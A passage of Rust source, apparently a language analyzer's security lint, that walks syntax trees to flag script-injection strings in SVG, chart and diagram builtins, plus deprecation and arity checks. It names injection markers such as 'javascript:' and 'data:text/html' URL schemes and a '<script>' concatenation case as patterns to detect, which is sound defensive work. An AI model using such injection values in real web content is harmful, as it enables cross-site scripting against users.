                        if let Expr::StringLit { value: s, .. } = content_expr {
                            if let Some(reason) = detect_xss_payload(s) {
                                result.warnings.push(SpannedError::at_expr(
                                    content_expr,
                                    format!(
                                        "security: {}({} arg) string literal {} — runtime will escape, but review intent",
                                        name, content_idx + 1, reason
                                    ),
                                ));
                            }
                        }
                    }
                }
                // Special case for chart_* builtins: their `label` field
                // lives inside `data: List<Struct{...}>` at arg 0. The list
                // element shape varies:
                //   chart_bar / chart_donut / chart_line / chart_area:
                //     {label, value}  — label first
                //   chart_scatter:
                //     {x, y, label?}  — label third, optional
                //   chart_boxplot:
                //     {label, values} — label first, but values is a List
                // scan_chart_labels looks up `label` BY NAME, so it works
                // uniformly across all these list-of-struct shapes.
                //
                // chart_radar has a DIFFERENT top-level shape
                // (Struct{axes, series}, not List<Struct>), so it gets
                // its own scanner (scan_radar_labels) that walks both
                // the `axes` List<String> and the `series[].name` field.
                //
                // chart_heatmap is intentionally NOT scanned — its data
                // is `List<List<Float>>` (pure numeric, no user text).
                // Runtime escapes label text via escape_html_chars, so
                // these are WARNINGs (suspicious intent) not ERRORs.
                if name == "chart_bar"
                    || name == "chart_donut"
                    || name == "chart_line"
                    || name == "chart_area"
                    || name == "chart_scatter"
                    || name == "chart_boxplot"
                    || name == "chart_waterfall"
                {
                    scan_chart_labels(name, args, result);
                }
                if name == "chart_radar" {
                    scan_radar_labels(name, args, result);
                }
                // Наряд №81 Block 6: diagram scanners.
                //   diagram_tree / diagram_org_chart — recursive Struct,
                //     need scan_tree_labels_recursive (NOT the flat
                //     scan_chart_labels — that one only goes one level
                //     deep and would miss injections at children[2].label
                //     or deeper).
                //   diagram_flowchart — two independent lists (nodes,
                //     edges), each with its own label field. Scanned
                //     separately by scan_flowchart_labels.
                //   diagram_layers — flat list, label + description.
                //     scan_layers_labels checks both fields.
                if name == "diagram_tree" {
                    if let Some(arg0) = args.first() {
                        scan_tree_labels_recursive(name, arg0, "root", false, result);
                    }
                }
                if name == "diagram_org_chart" {
                    if let Some(arg0) = args.first() {
                        scan_tree_labels_recursive(name, arg0, "root", true, result);
                    }
                }
                if name == "diagram_flowchart" {
                    scan_flowchart_labels(name, args, result);
                }
                if name == "diagram_layers" {
                    scan_layers_labels(name, args, result);
                }
                // Наряд №82 Block 6: temporal & process diagram scanners.
                //   diagram_sequence — Struct{actors: List<String>, messages: ...}.
                //     actors is List<String> (special case — direct StringLit
                //     scan, no StructLit unwrap). messages[].label is rendered.
                //     Scanned by scan_sequence_labels.
                //   diagram_timeline — flat List<Struct{date, label, description?}>.
                //     3 string fields — scan_timeline_labels checks all three.
                //   diagram_gantt — flat List<Struct{task, start, duration}>.
                //     Only `task` is rendered — scan_gantt_labels checks it.
                //   diagram_process / diagram_loop — same shape as diagram_layers
                //     (List<Struct{label, description?}>) — REUSES
                //     scan_layers_labels (no need to write a new scanner for
                //     an identical shape — "не писать заново" per spec).
                if name == "diagram_sequence" {
                    scan_sequence_labels(name, args, result);
                }
                if name == "diagram_timeline" {
                    scan_timeline_labels(name, args, result);
                }
                if name == "diagram_gantt" {
                    scan_gantt_labels(name, args, result);
                }
                if name == "diagram_process" || name == "diagram_loop" {
                    scan_layers_labels(name, args, result);
                }
                // Наряд №83 Block 6: sets & comparison diagram scanners.
                //   diagram_venn — Struct{circles: [{label, value?}], overlap_label?}.
                //     Special scanner: overlap_label is a TOP-LEVEL field
                //     (not in circles[]), easy to forget — scan_venn_labels
                //     checks both the nested circles[].label and the top-level
                //     overlap_label in one pass.
                //   diagram_quadrant — Struct{x_axis_label, y_axis_label, items: [...]}.
                //     BOTH axis labels are top-level fields. scan_quadrant_labels
                //     checks both axis labels + items[].label.
                //   diagram_pyramid / diagram_nested — same flat shape as
                //     diagram_layers (List<Struct{label, value?}>) — REUSES
                //     scan_layers_labels (no new scanner for identical shape).
                //   diagram_medallion — List<Struct{icon?, label, value?}>.
                //     Only `label` is scanned; `icon` is a controlled enum
                //     (validated at runtime against 10 known svg_icon names),
                //     NOT free-form text — explicitly NOT scanned per spec.
                if name == "diagram_venn" {
                    scan_venn_labels(name, args, result);
                }
                if name == "diagram_quadrant" {
                    scan_quadrant_labels(name, args, result);
                }
                if name == "diagram_pyramid" || name == "diagram_nested" {
                    scan_layers_labels(name, args, result);
                }
                //   diagram_treemap (Наряд №1046) — same flat shape
                //     (List<Struct{label, value}>) — REUSES
                //     scan_layers_labels too.
                if name == "diagram_treemap" {
                    scan_layers_labels(name, args, result);
                }
                //   diagram_kanban (Наряд №1047) — the nested board:
                //     columns[].label + columns[].cards[].label/meta.
                if name == "diagram_kanban" {
                    scan_kanban_labels(name, args, result);
                }
                //   diagram_wardley (Наряд №1048) — the strategic map:
                //     components[].label + stages[].
                if name == "diagram_wardley" {
                    scan_wardley_labels(name, args, result);
                }
                if name == "diagram_medallion" {
                    scan_medallion_labels(name, args, result);
                }
                // Наряд №84 Block 7: data & state diagram scanners.
                //   diagram_er — Struct{entities:[{name, fields:[String]}],
                //     relations:[{from,to,label?}]}. Special scanner
                //     scan_er_labels walks the nested List<String> inside
                //     each entity (the third nesting form — see comment
                //     on the scanner for why this needs bespoke handling).
                //   diagram_state — Struct{states:[String], transitions:[...],
                //     initial?}. scan_state_labels scans states[] as a direct
                //     List<String>, transitions[].label as rendered text, and
                //     `initial` as a TOP-LEVEL String? field (overlap_label form).
                //   diagram_swimlane — Struct{lanes:[String], steps:[{lane,label,order}]}.
                //     scan_swimlane_labels scans lanes[] directly + steps[].label.
                //   diagram_data_flow / diagram_high_level / diagram_architecture —
                //     Struct{nodes:[{id,label,icon?}], edges:[{from,to,label?}]}.
                //     Same shape as diagram_flowchart (Н81) — REUSES
                //     scan_flowchart_labels (no new scanner for an identical
                //     shape, per spec). The `icon` field on diagram_architecture
                //     nodes is a controlled enum (validated against svg_icon's
                //     10 names at runtime), NOT free-form text — explicitly
                //     NOT scanned, same decision as diagram_medallion.
                if name == "diagram_er" {
                    scan_er_labels(name, args, result);
                }
                if name == "diagram_state" {
                    scan_state_labels(name, args, result);
                }
                if name == "diagram_swimlane" {
                    scan_swimlane_labels(name, args, result);
                }
                if name == "diagram_data_flow"
                    || name == "diagram_high_level"
                    || name == "diagram_architecture"
                {
                    scan_flowchart_labels(name, args, result);
                }
            }
            if SVG_NO_ESCAPE_BUILTINS.contains(&name.as_str()) {
                // Check ALL string-literal args — any of them could be an injection vector
                for (i, arg) in args.iter().enumerate() {
                    if let Expr::StringLit { value: s, .. } = arg {
                        if let Some(reason) = detect_xss_payload(s) {
                            result.errors.push(SpannedError::at_expr(
                                arg,
                                format!(
                                    "security: {}({} arg) string literal {} — this builtin does NOT auto-escape this argument; potential injection vector",
                                    name, i + 1, reason
                                ),
                            ));
                        }
                        // For svg_canvas, check viewbox arg specifically
                        if name == "svg_canvas" && i == 2 {
                            // viewbox should be 4 numbers — any other format is suspicious
                            let parts: Vec<&str> = s.split_whitespace().collect();
                            if parts.len() != 4 || parts.iter().any(|p| p.parse::<f64>().is_err()) {
                                result.warnings.push(SpannedError::at_expr(
                                    arg,
                                    format!(
                                        "security: svg_canvas viewbox argument should be 4 numbers, got {:?}",
                                        s
                                    ),
                                ));
                            }
                        }
                    } else {
                        // Recurse into non-literal expressions (concat, list, etc.)
                        // to catch <script> hidden inside e.g. "M 10 10 " + "<script>"
                        walk_expr_for_svg_security(arg, result, ctx);
                    }
                }
            }
            // Check for external URLs in non-whitelisted contexts
            // (e.g. svg_icon color, svg_text fill) — these are colors, not URLs,
            // but if someone passes "javascript:..." as a color, that's suspicious
            for (i, arg) in args.iter().enumerate() {
                if let Expr::StringLit { value: s, .. } = arg {
                    if s.starts_with("javascript:") || s.starts_with("data:text/html") {
                        result.errors.push(SpannedError::at_expr(
                            arg,
                            format!(
                                "security: {}({} arg) contains potentially dangerous URL scheme: {:?}",
                                name,
                                i + 1,
                                s
                            ),
                        ));
                    }
                }
            }
            // Recurse into arguments
            for arg in args {
                walk_expr_for_svg_security(arg, result, ctx);
            }
        }
        Expr::QualifiedCall { function, args, .. } => {
            for arg in args {
                walk_expr_for_svg_security(arg, result, ctx);
            }
            let _ = function;
        }
        Expr::BinaryOp {
            left: lhs,
            right: rhs,
            ..
        } => {
            // String concatenation: walk BOTH sides to scan all string literals.
            // If a StringLit appears inside a concat that's an arg to an SVG
            // no-escape builtin, the surrounding FnCall walker has already
            // recursed into us (via the `else` branch). Here we additionally
            // scan the immediate StringLit children of BinaryOp for XSS payloads
            // — this catches concat expressions where the FnCall walker didn't
            // flag them because the payload is buried inside a BinaryOp.
            if let Expr::StringLit { value: s, .. } = lhs.as_ref() {
                if let Some(reason) = detect_xss_payload(s) {
                    // This is a WARNING only — we don't know if this concat
                    // feeds an SVG context. The FnCall walker will escalate
                    // to ERROR if appropriate.
                    result.warnings.push(SpannedError::at_expr(
                        lhs.as_ref(),
                        format!(
                            "security: string literal in concatenation {} — review usage",
                            reason
                        ),
                    ));
                }
            }
            if let Expr::StringLit { value: s, .. } = rhs.as_ref() {
                if let Some(reason) = detect_xss_payload(s) {
                    result.warnings.push(SpannedError::at_expr(
                        rhs.as_ref(),
                        format!(
                            "security: string literal in concatenation {} — review usage",
                            reason
                        ),
                    ));
                }
            }
            walk_expr_for_svg_security(lhs, result, ctx);
            walk_expr_for_svg_security(rhs, result, ctx);
        }
        Expr::IfElse {
            condition: cond,
            then_branch: then_e,
            else_branch: else_e,
            ..
        } => {
            walk_expr_for_svg_security(cond, result, ctx);
            walk_expr_for_svg_security(then_e, result, ctx);
            walk_expr_for_svg_security(else_e, result, ctx);
        }
        Expr::List { items, .. } => {
            for item in items {
                walk_expr_for_svg_security(item, result, ctx);
            }
        }
        Expr::StructLit { fields, .. } => {
            for v in fields.values() {
                walk_expr_for_svg_security(v, result, ctx);
            }
        }
        Expr::FieldAccess { object: inner, .. } => {
            walk_expr_for_svg_security(inner, result, ctx);
        }
        Expr::IndexAccess {
            object: inner,
            index: idx,
            ..
        } => {
            walk_expr_for_svg_security(inner, result, ctx);
            walk_expr_for_svg_security(idx, result, ctx);
        }
        Expr::Try { expr: inner, .. } => {
            walk_expr_for_svg_security(inner, result, ctx);
        }
        Expr::BlockIfElse {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            walk_expr_for_svg_security(condition, result, ctx);
            for s in then_body {
                walk_stmt_for_svg_security(s, result, ctx);
            }
            for (cond, body) in else_ifs {
                walk_expr_for_svg_security(cond, result, ctx);
                for s in body {
                    walk_stmt_for_svg_security(s, result, ctx);
                }
            }
            if let Some(body) = else_body {
                for s in body {
                    walk_stmt_for_svg_security(s, result, ctx);
                }
            }
        }
        // №369: match-as-expression — walk scrutinee + arm bodies + else.
        Expr::MatchExpr {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            walk_expr_for_svg_security(scrutinee, result, ctx);
            for arm in arms {
                for s in arm.body() {
                    walk_stmt_for_svg_security(s, result, ctx);
                }
            }
            if let Some(eb) = else_body {
                for s in eb {
                    walk_stmt_for_svg_security(s, result, ctx);
                }
            }
        }
        // №332 (ADR-0164): perception constructions — no SVG surface;
        // ProvBind delegates to the inner construction.
        Expr::HandleSource { .. } => {}
        Expr::ProvBind { inner, .. } => walk_expr_for_svg_security(inner, result, ctx),
        Expr::StringLit { .. }
        | Expr::FloatLit { .. }
        | Expr::BoolLit { .. }
        | Expr::Ident { .. } => {}
    }
    let _ = ctx;
}

/// Walk a statement and run security check on every expression it contains.
fn walk_stmt_for_svg_security(stmt: &Statement, result: &mut AnalysisResult, ctx: &str) {
    match stmt {
        Statement::LetBinding { value, .. } | Statement::Assign { value, .. } => {
            walk_expr_for_svg_security(value, result, ctx);
        }
        Statement::Return { value: e, .. } => walk_expr_for_svg_security(e, result, ctx),
        Statement::ExprStmt { expr: e, .. } => walk_expr_for_svg_security(e, result, ctx),
        Statement::Each { iterable, body, .. } => {
            walk_expr_for_svg_security(iterable, result, ctx);
            for s in body {
                walk_stmt_for_svg_security(s, result, ctx);
            }
        }
        Statement::EachWithIndex { iterable, body, .. } => {
            walk_expr_for_svg_security(iterable, result, ctx);
            for s in body {
                walk_stmt_for_svg_security(s, result, ctx);
            }
        }
        Statement::While {
            condition, body, ..
        } => {
            walk_expr_for_svg_security(condition, result, ctx);
            for s in body {
                walk_stmt_for_svg_security(s, result, ctx);
            }
        }
        Statement::IfElseBlock {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            walk_expr_for_svg_security(condition, result, ctx);
            for s in then_body {
                walk_stmt_for_svg_security(s, result, ctx);
            }
            for (cond, body) in else_ifs {
                walk_expr_for_svg_security(cond, result, ctx);
                for s in body {
                    walk_stmt_for_svg_security(s, result, ctx);
                }
            }
            if let Some(body) = else_body {
                for s in body {
                    walk_stmt_for_svg_security(s, result, ctx);
                }
            }
        }
        Statement::IfThen {
            condition: cond,
            body,
            ..
        } => {
            walk_expr_for_svg_security(cond, result, ctx);
            for s in body {
                walk_stmt_for_svg_security(s, result, ctx);
            }
        }
        Statement::Match {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            walk_expr_for_svg_security(scrutinee, result, ctx);
            for arm in arms {
                match arm {
                    MatchArm::Compare(_, e, body) => {
                        walk_expr_for_svg_security(e, result, ctx);
                        for s in body {
                            walk_stmt_for_svg_security(s, result, ctx);
                        }
                    }
                    MatchArm::Exact(_, body)
                    | MatchArm::StartsWith(_, body)
                    | MatchArm::Contains(_, body) => {
                        for s in body {
                            walk_stmt_for_svg_security(s, result, ctx);
                        }
                    }
                }
            }
            if let Some(body) = else_body {
                for s in body {
                    walk_stmt_for_svg_security(s, result, ctx);
                }
            }
        }
        Statement::Break | Statement::Continue => {}
        // Наряд №266: memory statements carry user-controlled expressions —
        // scan them like any other expression carrier.
        Statement::Memorize(m) => walk_expr_for_svg_security(&m.value, result, ctx),
        Statement::Forget(f) => walk_expr_for_svg_security(&f.query, result, ctx),
        Statement::Relate(r) => {
            walk_expr_for_svg_security(&r.from, result, ctx);
            walk_expr_for_svg_security(&r.to, result, ctx);
        }
    }
}

/// Walk all declarations and run the SVG/HTML security lint.
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn svg_security_lint(declarations: &[Declaration], result: &mut AnalysisResult) {
    for decl in declarations {
        match decl {
            Declaration::Pattern(p) => {
                let ctx = format!("pattern {}", p.name);
                for s in &p.body {
                    walk_stmt_for_svg_security(s, result, &ctx);
                }
            }
            Declaration::Flow(f) => {
                let ctx = format!("flow {}", f.name);
                walk_expr_for_svg_security(&f.source, result, &ctx);
                for (_, branches) in &f.branch_defs {
                    for branch in branches {
                        // Branch bodies can contain expressions in pipeline steps
                        let _ = branch;
                    }
                }
            }
            Declaration::EntitySimple(e) => {
                let ctx = format!("entity {}", e.name);
                walk_expr_for_svg_security(&e.value, result, &ctx);
            }
            Declaration::EntityRecord(e) => {
                let ctx = format!("entity {}", e.name);
                for f in &e.fields {
                    walk_expr_for_svg_security(&f.value, result, &ctx);
                }
            }
            Declaration::MlogServer(srv) => {
                let ctx = "mlogserver".to_string();
                for route in &srv.routes {
                    for s in &route.body {
                        walk_stmt_for_svg_security(s, result, &ctx);
                    }
                }
            }
            Declaration::Template(t) => {
                // Template body is a raw string with {{ var }} placeholders,
                // not parsed statements. We do a simple text scan for XSS payloads.
                let ctx = format!("template {}", t.name);
                if let Some(reason) = detect_xss_payload(&t.body) {
                    result.errors.push(SpannedError::at_decl(
                        decl,
                        format!(
                            "security: template '{}' body {} — templates are raw HTML, no auto-escaping",
                            t.name, reason
                        ),
                    ));
                }
                let _ = ctx;
            }
            _ => {}
        }
    }
    // Suppress unused warning for is_whitelisted_url (kept for future URL-context checks)
    let _ = is_whitelisted_url("https://fonts.googleapis.com/css");
}

/// Helper: extract field names from an EntityType declaration.
fn get_type_fields<'a>(declarations: &'a [Declaration], type_name: &str) -> Option<Vec<&'a str>> {
    for decl in declarations {
        if let Declaration::EntityType(e) = decl {
            if e.name == type_name {
                return Some(e.fields.iter().map(|f| f.name.as_str()).collect());
            }
        }
    }
    None
}

/// №565 (gh#927; the audit 02.10 §7.2 W-3): the respond_html TWO-ARGUMENT
/// form is DEPRECATED — its sense depends on the CONTENT of the first
/// argument (a first token 100..=599 reads as an HTTP status, anything
/// else as a document title: `respond_html("200 причин выбрать нас",
/// body)` served HTTP 200 and silently dropped the title — and a DB- or
/// LLM-sourced string would decide the response's meaning at runtime).
/// One release carries this WARN-ONLY pass (the №474 posture: warnings
/// only, errors structurally untouched, no runtime change): every 2-arg
/// call whose first argument is NOT a string literal is announced with
/// the migration path (respond_html_status / respond_html_doc). A
/// LITERAL first argument keeps working silently this release (the
/// audit's exact wording); the removal comes no earlier than one
/// release with the warning in place. The walk mirrors the call walk's
/// surfaces (pattern bodies, route bodies, flows, entities) — the same
/// sites the arity checker sees.
fn respond_html_two_arg_warnings(declarations: &[Declaration]) -> Vec<SpannedError> {
    // The №532 report-only catch-alls: the walker reads only the variants
    // that can CARRY a call (patterns, entities, flows, route bodies; the
    // FnCall/operator/block/list/struct/match expressions); the wildcard
    // tails cover the literal/structural variants that carry no calls —
    // documented in docs/wildcard-tail-ledger.md.
    #[allow(clippy::wildcard_enum_match_arm)] // the Declaration tail (Import/Test/Reflex/... carry no callable surface this pass reads)
    fn walk_decls(declarations: &[Declaration], out: &mut Vec<SpannedError>) {
        for decl in declarations {
            match decl {
                Declaration::Pattern(p) => walk_stmts(&p.body, out),
                Declaration::EntitySimple(e) => walk_expr(&e.value, out),
                Declaration::EntityRecord(e) => {
                    for f in &e.fields {
                        walk_expr(&f.value, out);
                    }
                }
                Declaration::Flow(f) => {
                    walk_expr(&f.source, out);
                    for (_, branches) in &f.branch_defs {
                        for b in branches {
                            walk_expr(&b.condition.target, out);
                            walk_expr(&b.condition.threshold, out);
                        }
                    }
                }
                Declaration::MlogServer(srv) => {
                    for route in &srv.routes {
                        walk_stmts(&route.body, out);
                    }
                }
                _ => {}
            }
        }
    }

    #[allow(clippy::wildcard_enum_match_arm)] // the Expr tail (StringLit/FloatLit/BoolLit/Ident/HandleSource carry no sub-expressions)
    fn walk_expr(expr: &Expr, out: &mut Vec<SpannedError>) {
        if let Expr::FnCall { name, args, .. } = expr {
            if name == "respond_html" && args.len() == 2 {
                let literal_first = matches!(&args[0], Expr::StringLit { .. });
                if !literal_first {
                    out.push(SpannedError::at_expr(
                        expr,
                        "deprecated: respond_html(a, b) reads its sense from the first \
                         argument's CONTENT (a number-like string becomes an HTTP status, \
                         anything else a document title). Name the form explicitly: \
                         respond_html_status(status, body) or respond_html_doc(title, body) \
                         — №565, removal no earlier than one release with this warning",
                    ));
                }
            }
            for arg in args {
                walk_expr(arg, out);
            }
            return;
        }
        match expr {
            Expr::BinaryOp { left, right, .. } => {
                walk_expr(left, out);
                walk_expr(right, out);
            }
            Expr::IfElse {
                condition,
                then_branch,
                else_branch,
                ..
            } => {
                walk_expr(condition, out);
                walk_expr(then_branch, out);
                walk_expr(else_branch, out);
            }
            Expr::FieldAccess { object, .. } => walk_expr(object, out),
            Expr::IndexAccess { object, index, .. } => {
                walk_expr(object, out);
                walk_expr(index, out);
            }
            Expr::Try { expr: inner, .. } => walk_expr(inner, out),
            Expr::List { items, .. } => {
                for i in items {
                    walk_expr(i, out);
                }
            }
            Expr::StructLit { fields, .. } => {
                for v in fields.values() {
                    walk_expr(v, out);
                }
            }
            Expr::BlockIfElse {
                condition,
                then_body,
                else_ifs,
                else_body,
                ..
            } => {
                walk_expr(condition, out);
                walk_stmts(then_body, out);
                for (cond, body) in else_ifs {
                    walk_expr(cond, out);
                    walk_stmts(body, out);
                }
                if let Some(body) = else_body {
                    walk_stmts(body, out);
                }
            }
            Expr::MatchExpr {
                scrutinee,
                arms,
                else_body,
                ..
            } => {
                walk_expr(scrutinee, out);
                for arm in arms {
                    match arm {
                        MatchArm::Compare(_, e, body) => {
                            walk_expr(e, out);
                            walk_stmts(body, out);
                        }
                        MatchArm::Exact(_, body)
                        | MatchArm::StartsWith(_, body)
                        | MatchArm::Contains(_, body) => walk_stmts(body, out),
                    }
                }
                if let Some(body) = else_body {
                    walk_stmts(body, out);
                }
            }
            Expr::ProvBind { inner, .. } => walk_expr(inner, out),
            _ => {}
        }
    }

    fn walk_stmts(stmts: &[Statement], out: &mut Vec<SpannedError>) {
        for stmt in stmts {
            match stmt {
                Statement::LetBinding { value, .. } | Statement::Assign { value, .. } => {
                    walk_expr(value, out)
                }
                Statement::Return { value: e, .. } | Statement::ExprStmt { expr: e, .. } => {
                    walk_expr(e, out)
                }
                Statement::Each { iterable, body, .. }
                | Statement::EachWithIndex { iterable, body, .. } => {
                    walk_expr(iterable, out);
                    walk_stmts(body, out);
                }
                Statement::While {
                    condition, body, ..
                } => {
                    walk_expr(condition, out);
                    walk_stmts(body, out);
                }
                Statement::IfElseBlock {
                    condition,
                    then_body,
                    else_ifs,
                    else_body,
                    ..
                } => {
                    walk_expr(condition, out);
                    walk_stmts(then_body, out);
                    for (cond, body) in else_ifs {
                        walk_expr(cond, out);
                        walk_stmts(body, out);
                    }
                    if let Some(body) = else_body {
                        walk_stmts(body, out);
                    }
                }
                Statement::IfThen {
                    condition: cond,
                    body,
                    ..
                } => {
                    walk_expr(cond, out);
                    walk_stmts(body, out);
                }
                Statement::Match {
                    scrutinee,
                    arms,
                    else_body,
                    ..
                } => {
                    walk_expr(scrutinee, out);
                    for arm in arms {
                        match arm {
                            MatchArm::Compare(_, e, body) => {
                                walk_expr(e, out);
                                walk_stmts(body, out);
                            }
                            MatchArm::Exact(_, body)
                            | MatchArm::StartsWith(_, body)
                            | MatchArm::Contains(_, body) => walk_stmts(body, out),
                        }
                    }
                    if let Some(body) = else_body {
                        walk_stmts(body, out);
                    }
                }
                Statement::Memorize(m) => walk_expr(&m.value, out),
                Statement::Forget(f) => walk_expr(&f.query, out),
                Statement::Relate(r) => {
                    walk_expr(&r.from, out);
                    walk_expr(&r.to, out);
                }
                Statement::Break | Statement::Continue => {}
            }
        }
    }

    let mut out = Vec::new();
    walk_decls(declarations, &mut out);
    out
}

/// Walk an expression tree, checking FnCall arity and detecting undefined functions.
fn check_expr_calls(
    expr: &Expr,
    builtin_names: &HashSet<String>,
    pattern_param_counts: &HashSet<(String, usize)>,
    learnable_names: &HashSet<String>,
    errors: &mut Vec<SpannedError>,
) {
    // №958 (the audit 12.11 M-1): the AST-walk depth guard — the second
    // line under the parser pre-scan.
    let _dg_958 = crate::depth_guard::DepthGuard::enter();
    if crate::depth_guard::DepthGuard::exceeded() {
        errors.push(SpannedError::at_expr(
            expr,
            crate::depth_guard::INPUT_TOO_DEEP_MSG.to_string(),
        ));
        return;
    }
    if let Expr::FnCall { name, args, .. } = expr {
        let is_known = builtin_names.contains(name)
            || pattern_param_counts.iter().any(|(n, _)| n == name)
            || learnable_names.contains(name);

        const INTERCEPTED_FUNCTIONS: &[&str] = &["recall_top_k"];

        if !is_known && !INTERCEPTED_FUNCTIONS.contains(&name.as_str()) {
            // №799 (T2, gh#1488): a PARKED builtin's name is KNOWN to the
            // registry source even when the row does not compile into
            // THIS build (the feature gate, the C3 (a) tiers) — the
            // refusal names the feature and the parking basis instead of
            // the lie "undefined". The finding blocks the run/serve
            // gates like every semantic finding (the exemption list
            // stays empty; №523).
            if let Some(parked) = crate::builtins::parked::parked_spec(name) {
                errors.push(
                    SpannedError::at_expr(expr, crate::builtins::parked::refusal_message(parked))
                        .with_kind(SemanticErrorKind::BuiltinParked),
                );
            } else {
                // Наряд №165: span taken from the FnCall expression itself —
                // the call site is the natural place to point the squiggle.
                // Наряд №523: the finding carries the structured
                // UNDEFINED_FUNCTION kind — the blocking gates classify by
                // the enum, never by the message text.
                errors.push(
                    SpannedError::at_expr(
                        expr,
                        format!(
                            "undefined: function '{}' is not a builtin, pattern, or learnable",
                            name
                        ),
                    )
                    .with_kind(SemanticErrorKind::UndefinedFunction),
                );
            }
        }

        // Check builtin arity
        if builtin_names.contains(name) {
            // №523: DYNAMIC-ARITY builtins — the registry's (min..=max)
            // spec cannot state their real contract, so the static check
            // stays silent here and the builtin itself remains the loud
            // runtime validator:
            //   * forget — two real surfaces: the №72 memory form
            //     forget(query, days?) [1..2, served by the TW/VM
            //     intercepts in memory_ops.rs] and the registry form
            //     forget(handle, key, grant, dry_run?) [3..4]. The union
            //     is non-contiguous; one spec cannot say it.
            //   * render — the template's parameter list is DATA (№115);
            //     the 1-arg form is the №448 taint-lift surface. Unbounded.
            // The №523 run gate surfaced both drifts (examples/p72,
            // examples/leak/ok_448_*). One named place, structured by
            // name — the same posture as is_exempt_from_blocking.
            let dynamic_arity = matches!(name.as_str(), "forget" | "render");
            if !dynamic_arity {
                if let Err(e) = crate::builtins::check_builtin_arity(name, args.len()) {
                    errors.push(SpannedError::at_expr(expr, e));
                }
            }

            // №799 (T2, gh#1488): the experimental tier warns on CHECK —
            // never an error (the exit-0 semantics). The finding rides
            // the errors vec with its OWN kind and check_program
            // partitions it into `warnings` at the tail (the ONE place):
            // the blocking gates never see it, the human output carries
            // the [BUILTIN_EXPERIMENTAL] class prefix.
            if let Some(spec) = crate::builtins::registry::spec_by_name(name) {
                if spec.tier == "experimental" {
                    errors.push(
                        SpannedError::at_expr(
                            expr,
                            format!(
                                "[BUILTIN_EXPERIMENTAL] {} is experimental — it may change \
                                 or refuse without notice (tier: experimental)",
                                name
                            ),
                        )
                        .with_kind(SemanticErrorKind::BuiltinExperimental),
                    );
                }
            }
        }

        // Check pattern param count
        for (pname, pcount) in pattern_param_counts {
            if *pname == *name && !builtin_names.contains(name) {
                if args.len() != *pcount {
                    errors.push(SpannedError::at_expr(
                        expr,
                        format!(
                            "function '{}' expects {} argument(s), got {}",
                            name,
                            pcount,
                            args.len()
                        ),
                    ));
                }
                break;
            }
        }

        // Recurse into arguments
        for arg in args {
            check_expr_calls(
                arg,
                builtin_names,
                pattern_param_counts,
                learnable_names,
                errors,
            );
        }
    } else if let Expr::BinaryOp {
        left,
        op: _op,
        right,
        ..
    } = expr
    {
        check_expr_calls(
            left,
            builtin_names,
            pattern_param_counts,
            learnable_names,
            errors,
        );
        check_expr_calls(
            right,
            builtin_names,
            pattern_param_counts,
            learnable_names,
            errors,
        );
    } else if let Expr::IfElse {
        condition: cond,
        then_branch: then_br,
        else_branch: else_br,
        ..
    } = expr
    {
        check_expr_calls(
            cond,
            builtin_names,
            pattern_param_counts,
            learnable_names,
            errors,
        );
        check_expr_calls(
            then_br,
            builtin_names,
            pattern_param_counts,
            learnable_names,
            errors,
        );
        check_expr_calls(
            else_br,
            builtin_names,
            pattern_param_counts,
            learnable_names,
            errors,
        );
    } else if let Expr::List { items, .. } = expr {
        for item in items {
            check_expr_calls(
                item,
                builtin_names,
                pattern_param_counts,
                learnable_names,
                errors,
            );
        }
    } else if let Expr::IndexAccess {
        object: inner,
        index: idx,
        ..
    } = expr
    {
        check_expr_calls(
            inner,
            builtin_names,
            pattern_param_counts,
            learnable_names,
            errors,
        );
        check_expr_calls(
            idx,
            builtin_names,
            pattern_param_counts,
            learnable_names,
            errors,
        );
    } else if let Expr::StructLit { fields, .. } = expr {
        for v in fields.values() {
            check_expr_calls(
                v,
                builtin_names,
                pattern_param_counts,
                learnable_names,
                errors,
            );
        }
    }
}

/// Extract expressions from a statement and walk them for arity/undefined checks.
fn check_stmt_exprs(
    stmt: &Statement,
    builtin_names: &HashSet<String>,
    pattern_param_counts: &HashSet<(String, usize)>,
    learnable_names: &HashSet<String>,
    errors: &mut Vec<SpannedError>,
) {
    match stmt {
        Statement::LetBinding { value, .. } => {
            check_expr_calls(
                value,
                builtin_names,
                pattern_param_counts,
                learnable_names,
                errors,
            );
        }
        Statement::Assign { value, .. } => {
            check_expr_calls(
                value,
                builtin_names,
                pattern_param_counts,
                learnable_names,
                errors,
            );
        }
        Statement::Return { value: expr, .. } => {
            check_expr_calls(
                expr,
                builtin_names,
                pattern_param_counts,
                learnable_names,
                errors,
            );
        }
        Statement::ExprStmt { expr, .. } => {
            check_expr_calls(
                expr,
                builtin_names,
                pattern_param_counts,
                learnable_names,
                errors,
            );
        }
        Statement::Each { iterable, body, .. } => {
            check_expr_calls(
                iterable,
                builtin_names,
                pattern_param_counts,
                learnable_names,
                errors,
            );
            for s in body {
                check_stmt_exprs(
                    s,
                    builtin_names,
                    pattern_param_counts,
                    learnable_names,
                    errors,
                );
            }
        }
        Statement::EachWithIndex { iterable, body, .. } => {
            check_expr_calls(
                iterable,
                builtin_names,
                pattern_param_counts,
                learnable_names,
                errors,
            );
            for s in body {
                check_stmt_exprs(
                    s,
                    builtin_names,
                    pattern_param_counts,
                    learnable_names,
                    errors,
                );
            }
        }
        Statement::While {
            condition, body, ..
        } => {
            check_expr_calls(
                condition,
                builtin_names,
                pattern_param_counts,
                learnable_names,
                errors,
            );
            for s in body {
                check_stmt_exprs(
                    s,
                    builtin_names,
                    pattern_param_counts,
                    learnable_names,
                    errors,
                );
            }
        }
        Statement::IfElseBlock {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            check_expr_calls(
                condition,
                builtin_names,
                pattern_param_counts,
                learnable_names,
                errors,
            );
            for s in then_body {
                check_stmt_exprs(
                    s,
                    builtin_names,
                    pattern_param_counts,
                    learnable_names,
                    errors,
                );
            }
            for (cond, body) in else_ifs {
                check_expr_calls(
                    cond,
                    builtin_names,
                    pattern_param_counts,
                    learnable_names,
                    errors,
                );
                for s in body {
                    check_stmt_exprs(
                        s,
                        builtin_names,
                        pattern_param_counts,
                        learnable_names,
                        errors,
                    );
                }
            }
            if let Some(else_body) = else_body {
                for s in else_body {
                    check_stmt_exprs(
                        s,
                        builtin_names,
                        pattern_param_counts,
